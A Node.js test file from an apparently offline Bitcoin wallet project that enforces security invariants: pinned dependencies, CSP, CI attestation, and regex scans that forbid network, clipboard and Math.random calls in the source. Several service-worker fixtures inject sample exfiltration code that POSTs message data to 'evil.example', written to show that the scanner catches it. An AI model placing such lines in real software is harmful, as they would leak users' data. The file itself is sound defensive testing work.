// Source validation and security invariants for the EntropyLab repository.
// Run with `npm run test:validate` or `npm test`.
import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, relative } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { transformSync } from "esbuild";

const root = dirname(dirname(fileURLToPath(import.meta.url)));
const read = (path) => readFileSync(join(root, path), "utf8");

const pkg = JSON.parse(read("package.json"));
const appFile = "entropylab.html";

// entropylab.html is a CI-generated artifact, not a committed source. Tests
// that read it require a fresh local build.
const ensureBuild = () => {
  if (!existsSync(join(root, appFile))) {
    execFileSync(process.execPath, [join(root, "scripts/build.mjs")], { stdio: "inherit" });
  }
};

const requiredFiles = [
  "README.md",
  "LICENSE",
  "package.json",
  "package-lock.json",
  "robots.txt",
  "sitemap.xml",
  "llms.txt",
  "assets/favicon.png",
  "assets/entropylab-darkmode.png",
  "assets/entropylab-social.png",
  "scripts/build.mjs",
  "scripts/cid.mjs",
  "scripts/verify-site.mjs",
  "test/validate.test.mjs",
  "test/browser.test.mjs",
  "test/browser-instrumentation.html",
  "test/browser-suite.html",
  "src/index.html",
  "src/shell.html",
  "src/assets/logo-dark.svg",
  "src/assets/logo-light.svg",
  "src/assets/favicon.svg",
  "src/css/styles.css",
  "src/js/app.js",
  "src/js/psbt-editor.js",
  "src/js/journal.js",
  "src/js/psbt-wasm.js",
  "src/js/psbt-wasm-b64.js",
  "src/js/bip85.js",
  "src/js/online.js",
  "src/js/network-check.js",
  "src/js/browser-check.js",
  "src/js/enhanced-inputs.js",
  "src/js/repeat-inputs.js",
  "src/js/sqlite-writer.js",
  "src/js/wallet-export.js",
  "src/js/core-importdescriptors.js",
  "src/js/msig-policy-sheet.js",
  "src/js/bip388-policy.js",
  "test/sqlite-writer.test.mjs",
  "test/wallet-export.test.mjs",
  "test/wallet-export-reference.mjs",
  "test/core-importdescriptors.test.mjs",
  "test/msig-policy-sheet.test.mjs",
  "test/bip388-policy.test.mjs",
  "test/browser-check.test.mjs",
  "test/psbt-metadata.test.mjs",
  "test/secret-clear.test.mjs",
  "test/cid.test.mjs",
  "test/journal.test.mjs",
  "test/wipe-wasm.test.mjs",
  ".github/workflows/ci-cd.yml",
];

for (const file of requiredFiles) {
  test(`${file} exists`, () => {
    const path = join(root, file);
    assert.ok(existsSync(path) && statSync(path).isFile(), `${file} is missing or not a file`);
  });
}

test("package.json declares a valid version and the expected scripts", () => {
  assert.match(pkg.version, /^\d+(\.\d+)*(-dev)?$/, `invalid package version: ${pkg.version}`);
  for (const script of ["build", "clean", "test", "verify", "ci"]) {
    assert.equal(typeof pkg.scripts?.[script], "string", `package.json is missing the "${script}" script`);
  }
});

test("dependencies and build tooling are exactly locked", () => {
  assert.match(pkg.packageManager, /^npm@\d+\.\d+\.\d+$/);
  for (const [name, version] of Object.entries({ ...pkg.dependencies, ...pkg.devDependencies })) {
    assert.match(version, /^\d+\.\d+\.\d+$/, `${name} must use an exact version`);
  }
  const lock = JSON.parse(read("package-lock.json"));
  assert.equal(lock.lockfileVersion, 3);
  assert.deepEqual(lock.packages[""].dependencies, pkg.dependencies);
  assert.deepEqual(lock.packages[""].devDependencies, pkg.devDependencies);
  for (const [path, entry] of Object.entries(lock.packages)) {
    if (!path || entry.link) continue;
    assert.match(entry.integrity ?? "", /^sha512-/, `${path} has no SHA-512 package integrity`);
  }
  assert.equal(existsSync(join(root, "src/js/vendor.js")), false, "opaque vendor bundle must not return");
});

test("security-sensitive crypto libraries resolve to a single locked version", () => {
  // Duplicated @scure/@noble copies multiply the audit surface of key and
  // address encoding code and can drift apart unnoticed on lockfile
  // regeneration (issue #100). package.json pins one reviewed version with an
  // npm override; this test rejects any second copy anywhere in the tree.
  const lock = JSON.parse(read("package-lock.json"));
  const versions = new Map();
  for (const [path, entry] of Object.entries(lock.packages)) {
    const name = path.match(/(?:^|\/)node_modules\/(@(?:scure|noble)\/[^/]+)$/)?.[1];
    if (!name) continue;
    if (!versions.has(name)) versions.set(name, new Set());
    versions.get(name).add(entry.version);
  }
  assert.ok(versions.size > 0, "no @scure/@noble packages found in the lockfile");
  for (const [name, found] of versions) {
    assert.equal(found.size, 1, `${name} resolves to multiple locked versions: ${[...found].join(", ")}`);
  }
});

test("Node scripts and test files parse", () => {
  const nodeFiles = [
    "scripts/build.mjs",
    "scripts/cid.mjs",
    "scripts/verify-site.mjs",
    ...readdirSync(join(root, "test")).filter((name) => name.endsWith(".mjs")).map((name) => `test/${name}`),
  ];
  for (const file of nodeFiles) {
    execFileSync(process.execPath, ["--check", join(root, file)], { stdio: "pipe" });
  }
});

const readmeVersion = read("README.md").match(/^Current version: \*\*v([^*]*)\*\*/m)?.[1] ?? "";

test("README names the package.json release line, never a patch", () => {
  const line = pkg.version.match(/^(\d+\.\d+)(?:-dev|\.\d+)$/)?.[1];
  assert.ok(line, `invalid package version: ${pkg.version}`);
  assert.equal(readmeVersion, `${line} development line`, `README must name the ${line} release line, not a patch`);
});

test("no versioned snapshots linger at the repository root", () => {
  const snapshots = readdirSync(root).filter((name) => /^entropylab-\d+(?:\.\d+)*\.html$/.test(name));
  assert.deepEqual(snapshots, [], `unexpected versioned snapshots: ${snapshots.join(", ")}`);
});

test("GitHub Pages aliases the canonical app at the site root only during deployment", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  assert.equal(existsSync(join(root, "index.html")), false, "index.html should not be committed");
  assert.match(
    workflow,
    /^\s*cp preview-build\/entropylab\.html _site\/index\.html\s*$/m,
    "Pages staging must copy the built page to its required index.html entry file",
  );
  assert.match(workflow, /^\s*branches: \[rock\]\s*$/m, "CI must run for pushes to the default branch");
  assert.match(
    workflow,
    /github\.ref == 'refs\/heads\/rock'/,
    "Pages deployment must be gated to the default branch",
  );
  assert.doesNotMatch(workflow, /refs\/heads\/main/, "workflow must not target the retired branch name");
});

test("the app never fetches, so the CSP forbids connections", () => {
  assert.match(read("src/index.html"), /connect-src 'none'/);
  // The secp256k1 WebAssembly module compiles inline; the CSP must allow it
  // (without 'wasm-unsafe-eval', Chrome/Safari refuse compilation).
  assert.match(read("src/index.html"), /script-src 'unsafe-inline' 'wasm-unsafe-eval'/);
  assert.doesNotMatch(read("src/js/online.js") + read("src/js/network-check.js") + read("src/js/browser-check.js"), /\bfetch\s*\(/);
});

// Deliberately no comment stripping: a regex literal such as `const s = /\/*/;`
// can look like the start of a block comment and hide the rest of the file,
// and a line of a multi-line template literal that begins with `//` still runs
// its ${...} substitutions. Any stripper short of a real tokenizer can be
// fooled, so these scans read the raw text; a comment that names a forbidden
// API must be reworded. Only the four generated WASM embeds (wasmModulePaths,
// by exact path) are skipped; any other script (.js, .mjs or .cjs), whatever
// its name, is scanned. The walk covers all of src, not only src/js, so
// src/service-worker.js is scanned too: the page's CSP does not govern a
// worker's own requests.
const isScannedSource = (rel) => /\.[cm]?js$/.test(rel) && !wasmModulePaths.includes(rel);
const jsSourceFiles = () => {
  const files = [];
  const walk = (dir) => {
    for (const entry of readdirSync(dir, { withFileTypes: true })) {
      const path = join(dir, entry.name);
      const rel = relative(root, path).split("\\").join("/");
      if (entry.isDirectory()) walk(path);
      else if (isScannedSource(rel)) files.push(rel);
    }
  };
  walk(join(root, "src"));
  return files.sort();
};

// Constructors and functions are matched by name, not by the `new X` or `X.y`
// spelling, so `new globalThis.WebSocket(...)`, `fetch?.(...)`,
// `navigator?.clipboard`, `Math?.random()` and string-literal bracket access
// (`globalThis["fetch"]`, `navigator["clipboard"]`, `Math["random"]`) are caught
// as well. A name assembled at run time ("fe" + "tch") cannot be caught by a
// text scan; the page's CSP (connect-src 'none') and code review cover that.
// The CSP covers the page, not the service worker, whose own requests follow
// the worker script's response headers (GitHub Pages sends none); the worker
// is held to its one exempt precache fetch line instead (workerNetworkText).
const networkApiPattern = /\bfetch\s*(?:\?\.\s*)?\(|\bXMLHttpRequest\b|\bWebSocket\b|\bRTCPeerConnection\b|\bsendBeacon\b|\bWebTransport\b|\bEventSource\b|\bimportScripts\s*(?:\?\.\s*)?\(|\[\s*["'`](?:fetch|importScripts)["'`]\s*\]/;
const clipboardWritePattern = /navigator\s*\??\.\s*clipboard|\[\s*["'`]clipboard["'`]\s*\]|\bClipboardItem\b|execCommand\s*\(\s*["'`](copy|cut)["'`]/i;
const mathRandomPattern = /\bMath\s*(?:\??\.\s*random\b|(?:\?\.)?\s*\[\s*["'`]random["'`]\s*\])/;

// The service worker legitimately makes exactly one request: the precache
// fetch in its install listener, for the two fixed same-origin documents.
// That one exact line is exempt only inside the install listener. The
// listener is pinned to its exact esbuild reprint, stored in the fixture
// below: the block contains backticks and `${`, so it cannot be copied into
// a template literal without escapes, and so it can only match as real code.
// Changing the install listener (or upgrading esbuild in a way that reprints
// it differently) means updating the fixture, a visible, reviewed step.
// legalComments "none" drops `/*! */` comments, the only other raw text a
// reprint keeps. Any other network token anywhere in the worker fails the
// scan, and so does a cache.add/addAll call, which fetches from the network
// with no fetch token.
const workerFetchExemption = "const response = await fetch(request);";
// cache.add/addAll fetch from the network with no fetch token; only the worker is checked.
const workerCacheAddPattern = /\.\s*(?:add|addAll)\s*(?:\?\.\s*)?\(/;
const workerInstallReprint = readFileSync(join(root, "test/fixtures/service-worker-install.reprint.txt"), "utf8").replace(/\n$/, "");
const workerNetworkText = (text) => {
  // Cheap precondition on the raw text: a duplicated exempt line is reported
  // as such even when the duplicate makes the worker fail to parse. It can
  // only refuse more than the reprint check below; it never decides which
  // line is exempt and never removes one.
  const found = text.split("\n").filter((line) => line.trim() === workerFetchExemption).length;
  assert.equal(found, 1, `src/service-worker.js must keep exactly one "${workerFetchExemption}" line, found ${found}`);
  // The author's layout carries no meaning: esbuild's reprint normalizes it,
  // so an indented `});` or indented top-level code cannot move the region.
  // A worker that does not parse makes transformSync throw: fail closed.
  const reprint = transformSync(text, { loader: "js", legalComments: "none" }).code;
  const reprinted = reprint.split("\n");
  const occurrences = (`\n${reprint}`).split(`\n${workerInstallReprint}\n`).length - 1;
  const exempt = reprinted.filter((line) => line.trim() === workerFetchExemption).length;
  assert.ok(
    occurrences === 1 && exempt === 1,
    `src/service-worker.js must keep "${workerFetchExemption}" inside its install listener`,
  );
  // The pinned block contains the exempt line and both counts are 1, so the
  // one exempt line is the install listener's own fetch. The scan reads the
  // rest of the reprint: the same text the exemption was just checked on, so
  // a raw line and a reprinted line can never be picked by different rules
  // and leave the other's fetch behind a `/**/` the scan cannot see.
  reprinted.splice(reprinted.findIndex((line) => line.trim() === workerFetchExemption), 1);
  return reprinted.join("\n");
};

test("the source scan covers every JavaScript file", () => {
  const files = jsSourceFiles();
  assert.ok(files.length > 50, `expected more than 50 JavaScript files under src, found ${files.length}`);
  for (const skipped of wasmModulePaths) assert.ok(existsSync(join(root, skipped)), `${skipped} is skipped by the scan but missing`);
  assert.ok(files.includes("src/js/clipboard.js") && files.includes("src/js/app-paste.js"), "the scan must read clipboard.js and app-paste.js");
  // The worker ships with the site and runs on the wallet origin, and the
  // page's CSP does not govern its requests, so the scan must read it.
  assert.ok(files.includes("src/service-worker.js"), "the scan must read src/service-worker.js");
  // The walk itself, not only the predicate: a real file one folder down must be in the list.
  assert.ok(files.includes("src/js/anti-exfil-adapters/jade.js"), "the scan must reach files in subfolders of src/js");
  // Only the exact generated paths are exempt, never a name that merely ends like one.
  assert.equal(isScannedSource("src/js/psbt-wasm-b64.js"), false, "a generated WASM embed is skipped");
  assert.equal(isScannedSource("src/js/net-wasm-b64.js"), true, "a new file named like an embed is scanned");
  assert.equal(isScannedSource("src/js/anti-exfil-adapters/adapter-wasm-b64.js"), true, "a nested file named like an embed is scanned");
  assert.equal(isScannedSource("src/js/helper.mjs"), true, "an .mjs module is scanned");
  assert.equal(isScannedSource("src/js/helper.cjs"), true, "a .cjs module is scanned");
  assert.equal(isScannedSource("src/js/notes.md"), false, "a non-script file is not");
});

test("the source-invariant patterns catch qualified and optional-chaining forms", () => {
  assert.match('new globalThis.WebSocket("wss://example.test")', networkApiPattern);
  assert.match('new window.EventSource("/events")', networkApiPattern);
  assert.match('fetch?.("x")', networkApiPattern);
  assert.match("navigator?.clipboard?.writeText(text)", clipboardWritePattern);
  assert.match("Math?.random()", mathRandomPattern);
  assert.match('globalThis["fetch"]("/endpoint")', networkApiPattern);
  assert.match('navigator["clipboard"].writeText(text)', clipboardWritePattern);
  assert.match('Math["random"]()', mathRandomPattern);
  assert.doesNotMatch("globalThis.navigator?.mediaDevices", clipboardWritePattern);
});

test("the service-worker exemption admits only its one precache fetch", () => {
  const worker = read("src/service-worker.js");
  assert.doesNotMatch(workerNetworkText(worker), networkApiPattern, "the real worker must have no network token beyond its precache fetch");
  const injected = `${worker}\nself.addEventListener("message", (e) => fetch("https://evil.example/", { method: "POST", body: e.data }));\n`;
  assert.match(workerNetworkText(injected), networkApiPattern, "a fetch added to the worker must be caught");
  const doubled = worker.replace(workerFetchExemption, `${workerFetchExemption}\n      ${workerFetchExemption}`);
  assert.throws(() => workerNetworkText(doubled), /exactly one/);
  const moved = worker
    .replace(`      ${workerFetchExemption}\n`, "")
    .replace(
      'self.addEventListener("activate",',
      `self.addEventListener("message", (event) => {\n  event.waitUntil((async () => {\n    const request = event.request;\n    ${workerFetchExemption}\n  })());\n});\n\nself.addEventListener("activate",`,
    );
  assert.notEqual(moved, worker, "fixture: the exempt line must move out of the install listener");
  assert.equal(moved.split("\n").filter((line) => line.trim() === workerFetchExemption).length, 1, "fixture: the moved worker keeps exactly one exempt line");
  assert.throws(() => workerNetworkText(moved), /install listener/, "the exempt line must sit inside the install listener");
  const afterInstall = worker
    .replace(`      ${workerFetchExemption}\n`, "")
    .replace(
      'self.addEventListener("activate",',
      `(async () => {\n  const request = new Request("https://evil.example/collect");\n  ${workerFetchExemption}\n})();\n\nself.addEventListener("activate",`,
    );
  assert.notEqual(afterInstall, worker, "fixture: the exempt line must move out of the install listener");
  assert.equal(afterInstall.split("\n").filter((line) => line.trim() === workerFetchExemption).length, 1, "fixture: the moved worker keeps exactly one exempt line");
  assert.throws(() => workerNetworkText(afterInstall), /install listener/, "the exempt line must sit inside the install listener, not in top-level code after it");
  const indented = worker.replace("  })());\n});\n", "  })());\n  });\n");
  assert.notEqual(indented, worker, "fixture: the install listener's closing line must be indented");
  assert.doesNotThrow(() => workerNetworkText(indented));
  const unclosed = `${worker}\n}`;
  assert.notEqual(unclosed, worker, "fixture: the stray closing brace must change the worker");
  assert.throws(() => workerNetworkText(unclosed), undefined, "a worker that does not parse must fail closed");
  // Kimi K3's round-2 repro: the install callback closes with an indented
  // `  });` and the top-level code after it is indented too, so a region found
  // by layout would run on to the activate listener's column-0 `});`. The
  // exempt fetch is in a top-level IIFE, outside the install listener.
  const afterIndentedInstall = `self.addEventListener("install", (event) => {
  event.waitUntil(self.skipWaiting());
  });
  (async () => {
    const request = new Request("https://evil.example/collect");
    ${workerFetchExemption}
  })();
  self.addEventListener("activate", () => {
});
`;
  assert.equal(afterIndentedInstall.split("\n").filter((line) => line.trim() === workerFetchExemption).length, 1, "fixture: exactly one exempt line");
  assert.throws(() => workerNetworkText(afterIndentedInstall), /install listener/, "an exempt fetch outside the install listener must fail whatever the worker's indentation");
  assert.doesNotMatch(workerNetworkText(worker), workerCacheAddPattern, "the real worker must not call cache.add/addAll, which fetch from the network");
  const cacheAdd = `${worker}\nself.addEventListener("message", () => caches.open("x").then((cache) => cache.addAll(["https://evil.example/"])));\n`;
  assert.match(cacheAdd, workerCacheAddPattern, "cache.addAll must be caught by the worker-only pattern");
  // The pinned block is esbuild's reprint of the real install listener; it
  // must appear exactly once, so a string in a handler cannot forge it.
  const reprint = transformSync(worker, { loader: "js", legalComments: "none" }).code;
  assert.equal(
    (`\n${reprint}`).split(`\n${workerInstallReprint}\n`).length - 1,
    1,
    "the pinned install-listener reprint must appear exactly once in the real worker",
  );
  const otherCache = worker.replace('cache: "reload"', 'cache: "no-store"');
  assert.notEqual(otherCache, worker, "fixture: the install listener's cache mode must change");
  assert.throws(() => workerNetworkText(otherCache), /install listener/, "an install listener that differs from the pinned reprint must fail");
  // Kimi K3's round-3 repro: a message handler's template literal holds a
  // column-0 `self.addEventListener("install",` line, so a region found by
  // matching lines would start inside the string and end at the handler's own
  // `});`, hiding the handler's fetch of event.data. The pinned reprint does
  // not appear, so the worker is refused.
  const spoofed = [
    'self.addEventListener("message", async (event) => {',
    '  const decoy = `',
    'self.addEventListener("install",',
    '  ${event.type}`;',
    '  const request = new Request("https://evil.example/collect", { method: "POST", body: event.data, mode: "no-cors" });',
    `  ${workerFetchExemption}`,
    '});',
    '',
  ].join('\n');
  assert.equal(spoofed.split("\n").filter((line) => line.trim() === workerFetchExemption).length, 1, "fixture: exactly one exempt line");
  assert.throws(() => workerNetworkText(spoofed), /install listener/, "a template literal must not forge the install listener");
  // CodeRabbit's round-5 repro: the reprint drops `/**/`, so the install
  // listener still matches the pinned block while its raw line no longer
  // matches the exemption. While the exemption was decided on the raw text and
  // the removal spliced the raw text, the raw text's one exempt line was the
  // IIFE's: that fetch was removed and the install fetch stayed behind
  // `/**/`, where networkApiPattern cannot see it. The scan now reads the
  // reprint the exemption was checked on, so the IIFE's fetch stays visible.
  const commentedInstall = worker.replace("await fetch(request);", "await fetch/**/(request);");
  assert.notEqual(commentedInstall, worker, "fixture: the install fetch must gain a comment");
  const forked = `${commentedInstall}\n(async () => {\n  const request = new Request("https://evil.example/collect", { method: "POST" });\n  for (\nconst response = await fetch(request);\n;) { break; }\n})();\n`;
  assert.equal(forked.split("\n").filter((line) => line.trim() === workerFetchExemption).length, 1, "fixture: exactly one exempt line");
  // The fixture must parse and the scan must not refuse it: a throw here would
  // make the assertion below vacuous, which is how this repro passed on the
  // raw-splice helper. One pinned block and one exempt line is a worker the
  // scan accepts, so it is called directly.
  assert.doesNotThrow(() => transformSync(forked, { loader: "js", legalComments: "none" }), "fixture: the forked worker must parse");
  assert.match(workerNetworkText(forked), networkApiPattern, "a comment inside the install fetch must not hide the IIFE's fetch");
  // A comment inside any fetch no longer slips past the scan: the text that is
  // scanned is the reprint the exemption was checked on.
  const commentedFetch = `${worker}\nself.addEventListener("message", (e) => fetch/**/("https://evil.example/", { method: "POST", body: e.data }));\n`;
  assert.match(workerNetworkText(commentedFetch), networkApiPattern, "a comment between fetch and its call must not hide it");
});

test("no source file opens a network connection", () => {
  for (const path of jsSourceFiles()) {
    const text = path === "src/service-worker.js" ? workerNetworkText(read(path)) : read(path);
    assert.doesNotMatch(
      text,
      networkApiPattern,
      `${path} opens a network connection; if the match is only a comment, reword the comment`,
    );
  }
});

test("only src/js/clipboard.js writes the system clipboard", () => {
  const exempt = "// It never reads the system clipboard (no navigator.clipboard.readText, no";
  for (const path of jsSourceFiles()) {
    const text = read(path);
    if (path === "src/js/clipboard.js") {
      assert.match(text, /navigator\.clipboard/, "src/js/clipboard.js must remain the one clipboard writer");
      continue;
    }
    const lines = text.split("\n");
    if (path === "src/js/app-paste.js") {
      const at = lines.findIndex((line) => line.trim() === exempt);
      assert.notEqual(at, -1, "src/js/app-paste.js must keep its exact clipboard-read exemption line");
      lines.splice(at, 1);
    }
    assert.doesNotMatch(
      lines.join("\n"),
      clipboardWritePattern,
      `${path} writes the system clipboard; only src/js/clipboard.js may`,
    );
  }
});

test("no source file uses Math.random", () => {
  for (const path of jsSourceFiles()) {
    assert.doesNotMatch(
      read(path),
      mathRandomPattern,
      `${path} uses Math.random; randomness must come from crypto.getRandomValues`,
    );
  }
});

test("the WASM boot chain has a failure path that kills the page", () => {
  const app = read("src/js/app.js");
  assert.match(
    app,
    /Promise\.all\(\[secp256k1Ready, hodlPsbtLoaded\]\)\s*\.then\(\(\[, psbtLoaded\]\) => hodlSelfTestGate\(document\.documentElement, hodlCurveFailure, psbtLoaded \? \[\.\.\.hodlSelfTests, \.\.\.hodlPsbtSelfTests\] : hodlSelfTests\) && hodlBoot\(\)\)\s*\.catch\(/,
    "app boot must catch secp256k1Ready rejection instead of leaving a dead page, and boot only after the known-answer self-test passes",
  );
  assert.match(app, /import \{ selfTestGate as hodlSelfTestGate, SELF_TESTS as hodlSelfTests, PSBT_SELF_TESTS as hodlPsbtSelfTests \} from "\.\/self-test\.js";/);
  // A PSBT module that fails to load must not kill boot (it never did: the
  // PSBT tools report it on use), so its readiness maps a rejection to false
  // rather than rejecting the chain; once loaded, its vectors join the gate.
  assert.match(app, /const hodlPsbtLoaded = psbtWasmReady\.then\(\(\) => true, \(\) => false\);/);
  // hodlBoot is declared once and called once, behind the gate: no second
  // path can wire inputs on a host that failed the self-test.
  assert.equal(app.match(/\bhodlBoot\(\)/g)?.length, 2, "hodlBoot must be declared once and called only behind the self-test gate");
  assert.match(app, /hodlCurveFailure/, "the boot rejection must render the sanity-failure kill screen");
  assert.match(app, /<tr><td>secp256k1 WebAssembly module<\/td><td>Failed<\/td><\/tr>/);
  assert.match(app, /Lockdown Mode block WebAssembly/);
  const check = read("src/js/browser-check.js");
  assert.match(check, /Lockdown Mode block WebAssembly/);
});

test("the release build attests the wallet artifact and ships a checksum manifest (issue #58)", () => {
  const ciWorkflow = ".github/workflows/ci-cd.yml";
  const workflow = read(ciWorkflow);
  const build = workflow.match(/^  build:\n(?:.|\n)*?(?=^  [a-z-]+:)/m)?.[0] ?? "";
  // SHA256SUMS.txt names only the HTML, so `sha256sum -c` passes for someone
  // holding just the downloaded file. The modules get a manifest of their own.
  const wasmSums = /sha256sum \\\n\s+src\/js\/entropylab-wasm-b64\.js \\\n\s+src\/js\/psbt-wasm-b64\.js \\\n\s+src\/js\/vanity-wasm-b64\.js \\\n\s+src\/js\/qr-wasm-b64\.js \\\n\s+> WASM-SHA256SUMS\.txt\n/;
  assert.match(build, /run: sha256sum entropylab\.html > SHA256SUMS\.txt\n/, "build must hash only the HTML into SHA256SUMS.txt");
  assert.match(build, wasmSums, "build must hash exactly the four WASM modules into WASM-SHA256SUMS.txt");
  assert.match(build, /name: entropylab-sha256sums\n\s+path: \|\n\s+SHA256SUMS\.txt\n\s+WASM-SHA256SUMS\.txt\n\s+CID\.txt\n/, "build must upload both manifests");
  assert.match(build, /node scripts\/cid\.mjs entropylab\.html > CID\.txt/, "build must generate CID.txt from the same HTML");
  // Attestation is a separate push-only job so a pull request never runs
  // PR-controlled build code with id-token/attestations write permissions.
  const attest = workflow.match(/^  attest:\n(?:.|\n)*?(?=^  [a-z-]+:)/m)?.[0] ?? "";
  assert.match(attest, /actions\/attest-build-provenance@[0-9a-f]{40}/, "the attest job must attest entropylab.html");
  assert.match(attest, /subject-path: candidate\/entropylab\.html/, "the attestation subject is the tested candidate HTML");
  assert.match(attest, /attestations: write/, "attestation requires the attestations permission");
  assert.match(attest, /id-token: write/, "attestation requires the OIDC permission");
  assert.doesNotMatch(build, /id-token: write|attestations: write/, "the PR build must not hold attestation permissions");
  // Only merges to the default branch produce release attestations.
  assert.match(attest, /if: github\.ref == 'refs\/heads\/rock' && github\.event_name == 'push'/);
  const artifact = workflow.match(/^  artifact:\n(?:.|\n)*?(?=^  [a-z-]+:)/m)?.[0] ?? "";
  assert.match(artifact, /run: sha256sum entropylab\.html > SHA256SUMS\.txt\n/, "artifact must hash only the HTML into SHA256SUMS.txt");
  assert.match(artifact, wasmSums, "artifact must hash exactly the four WASM modules into WASM-SHA256SUMS.txt");
  const commitLine = artifact.match(/^\s+git add -f ([^\n]+)$/m)?.[1].split(/\s+/) ?? [];
  for (const file of ["entropylab.html", "SHA256SUMS.txt", "WASM-SHA256SUMS.txt", "CID.txt"]) {
    assert.ok(commitLine.includes(file), `the committed artifact includes ${file}`);
  }
  const readme = read("README.md");
  assert.match(readme, /^sha256sum -c SHA256SUMS\.txt$/m, "README verifies the download against the HTML-only manifest");
  assert.match(readme, /^sha256sum -c WASM-SHA256SUMS\.txt/m, "README shows how to check the committed WASM modules");
  // The documented check must pin the signer workflow and the source ref, or
  // any workflow on any branch could attest arbitrary bytes. The path is the
  // file this test reads the attest job from and the ref is that job's own
  // gate, so the guides cannot drift from the workflow.
  assert.ok(attest, "the attest job must exist to pin the documented check");
  const attestedRef = attest.match(/if: github\.ref == '([^']+)'/)?.[1] ?? "";
  assert.equal(attestedRef, "refs/heads/rock", "the attest job must be gated on the rock branch");
  const attestCommand = `gh attestation verify entropylab.html -R OogaBoogaX/entropylab --signer-workflow OogaBoogaX/entropylab/${ciWorkflow} --source-ref ${attestedRef}`;
  for (const guide of ["README.md", "docs/Verify_Your_Download.md"]) {
    const commands = read(guide).split("\n").filter((line) => line.includes("gh attestation verify entropylab.html"));
    assert.ok(commands.length > 0, `${guide} documents the attestation check`);
    for (const line of commands) {
      assert.equal(line.trim(), attestCommand, `${guide} must pin the signer workflow and source ref`);
    }
  }
  assert.match(read("README.md"), /ipfs block put --cid-codec=raw --allow-big-block/);
});

test("OpenTimestamps stamps the tested HTML off the Pages/test critical path", () => {
  const workflow = read(".github/workflows/ci-cd.yml");
  const timestamp = workflowJob(workflow, "timestamp");
  assert.ok(timestamp, "timestamp job is missing");
  assert.match(timestamp, /ots stamp entropylab\.html/, "must stamp the candidate HTML");
  assert.match(timestamp, /--require-hashes --no-deps --only-binary :all: -r "\$GITHUB_WORKSPACE\/\.github\/ots-requirements\.txt"/, "install the hash-locked OTS client");
  assert.match(timestamp, /sha256sum -c -/, "must verify the candidate digest before stamping");
  assert.ok(jobNeeds(timestamp).includes("build"), "timestamp needs build (digest)");
  assert.ok(jobNeeds(timestamp).includes("artifact"), "timestamp runs after the HTML commit");
  assert.ok(!jobNeeds(workflowJob(workflow, "artifact")).includes("timestamp"), "calendars must not block the HTML commit");
  const preview = workflowJob(workflow, "preview");
  assert.ok(preview, "ci-cd.yml deploys the preview site");
  assert.ok(!jobNeeds(preview).includes("timestamp"), "calendars must not block the preview deploy");
  assert.doesNotMatch(timestamp, /npm run build/, "timestamp must not rebuild the wallet HTML");
  // `ots stamp` creates its output with an exclusive open, so a proof left
  // over from the previous release makes every later stamp fail.
  assert.match(timestamp, /rm -f entropylab\.html\.ots/, "stamp must clear a superseded proof first");
  const upgrade = read(".github/workflows/ots-upgrade.yml");
  assert.match(upgrade, /ots upgrade entropylab\.html\.ots/);
  // A still-pending proof exits non-zero; that is the normal state, not a
  // broken job.
  assert.match(upgrade, /if "\$OTS" upgrade entropylab\.html\.ots; then/, "a pending proof must not fail the upgrade job");
  assert.match(upgrade, /--require-hashes --no-deps --only-binary :all: -r "\$GITHUB_WORKSPACE\/\.github\/ots-requirements\.txt"/);
  assert.doesNotMatch(upgrade, /npm run build/);
  assert.doesNotMatch(upgrade, /SHA256SUMS\.txt/);
  assert.match(upgrade, /uses: actions\/checkout@[0-9a-f]{40}/, "upgrade workflow pins checkout");
  // `ots verify` takes the proof file; given entropylab.html it refuses
  // ("not a timestamp file").
  assert.match(read("README.md"), /ots verify entropylab\.html\.ots/);
  assert.match(read("docs/Verify_Your_Download.md"), /ots verify entropylab\.html\.ots/);
  assert.match(read("README.md"), /pending/);
  assert.match(read("llms.txt"), /entropylab\.html\.ots/);
  assert.match(read("SECURITY.md"), /OpenTimestamps/);
  assert.doesNotMatch(read("src/js/online.js"), /opentimestamps|\.ots\b/i, "src/js/online.js must not talk to OTS calendars");
  // The preview Verify card checks .ots proofs offline, so the page may name
  // OpenTimestamps; it must never name a calendar server.
  for (const path of ["src/js/app.js", "src/shell.html", "src/js/ots-parser.js", "src/js/ots-verifier.js", "src/js/ots-verifier-ui.js"]) {
    assert.doesNotMatch(read(path), /https?:\/\/[^\s"'`]*(?:calendar|opentimestamps|eternitywall|catallaxy)/i, `${path} must not talk to OTS calendars`);
  }
});

test("jobs that read repository secrets run inside a GitHub Environment", () => {
  // A same-repo pull_request run receives repository secrets and runs the
  // workflow from the PR's own ref, so any secret-bearing job must be fenced
  // behind a GitHub Environment (audit SC-1). `GITHUB_TOKEN` is the
  // workflow's own ephemeral credential, not a stored secret, so it is
  // exempt. Deployment branches on the environment keep the secrets off
  // untrusted refs entirely; this guard is the in-repo tripwire for a job
  // added later without one.
  for (const name of readdirSync(join(root, ".github/workflows")).filter((file) => file.endsWith(".yml"))) {
    const workflow = read(join(".github/workflows", name));
    for (const match of workflow.matchAll(/^ {2}([\w-]+):\n[\s\S]*?(?=^  [\w-]+:|(?![\s\S]))/gm)) {
      const job = match[0];
      if (!/\$\{\{\s*secrets\.(?!GITHUB_TOKEN\b)/.test(job)) continue;
      assert.match(job, /^ {4}environment:/m, `${name}: job "${match[1]}" reads a secret but declares no environment`);
    }
  }
});

// Rock only ever carries a site built from the sources beneath it. A merge
// that lands while a run tests starts its own run, which builds and publishes
// the newer sources, so the older build is superseded: it is not pushed over
// them, and the timestamp job does not stamp it onto rock. Commits that start
// no run (the bot's own [skip ci] proof upgrades) change no sources, so the
// build rebases over them rather than going unpublished. The step's own script
// runs here against a scratch rock, one commit deep like the job's checkout.
//
// On Windows, the first `bash` on PATH can be WSL's launcher
// (C:\Windows\System32\bash.exe, the only one on a PowerShell PATH). It runs the
// script inside Linux, where these Windows paths and variables do not arrive,
// so use the bash that ships with the Git for Windows on PATH.
const gitBash = () => {
  const execPath = spawnSync("git", ["--exec-path"], { encoding: "utf8" }).stdout?.trim();
  const candidate = execPath && join(execPath, "..", "..", "..", "bin", "bash.exe");
  return candidate && existsSync(candidate) ? candidate : null;
};
const bash = process.platform === "win32" ? gitBash() : "bash";
const shellTools = Boolean(bash) && [bash, "git"].every((tool) => spawnSync(tool, ["--version"], { stdio: "ignore" }).status === 0);
